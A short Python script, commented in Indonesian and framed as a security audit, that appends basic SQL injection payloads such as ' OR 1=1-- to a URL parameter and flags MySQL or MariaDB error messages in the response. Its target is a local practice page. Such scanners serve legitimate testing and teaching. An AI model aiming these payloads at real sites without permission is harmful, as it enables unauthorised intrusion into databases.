import requests

def test_sqli(url):
    # Daftar payload standar untuk pengujian kerentanan SQL Injection
    payloads = ["'", "''", "' OR 1=1--", '" OR 1=1--']
    
    print(f"[*] Memulai Audit Keamanan pada: {url}")
    print("-" * 50)
    
    for p in payloads:
        # Injeksi payload ke dalam parameter URL target
        target_url = f"{url}{p}"
        
        try:
            # Transmisi permintaan HTTP GET ke server target
            response = requests.get(target_url)
            
            # Signature error database untuk identifikasi kerentanan
            error_keywords = [
                "mysql", 
                "sql syntax", 
                "mariadb", 
                "mysqli_sql_exception", 
                "you have an error in your sql syntax"
            ]
            
            # Analisis respon server terhadap kata kunci error
            content_lower = response.text.lower()
            
            for error in error_keywords:
                if error in content_lower:
                    print(f"\n[!] ALERT: INDIKASI KERENTANAN DITEMUKAN!")
                    print(f"[!] Target  : {target_url}")
                    print(f"[!] Payload : {p}")
                    print(f"[!] Bukti   : Signature error '{error}' terdeteksi")
                    print("-" * 50)
                    return True
                    
        except requests.exceptions.ConnectionError:
            print("[X] ERROR: Koneksi ke server gagal. Pastikan layanan server aktif.")
            return False

    print("\n[-] Hasil Audit: Tidak ditemukan kerentanan SQLi sederhana.")
    return False

# Konfigurasi target audit
target = "http://localhost/sql_sim/vulnerable.php?id=" 

if __name__ == "__main__":
    test_sqli(target)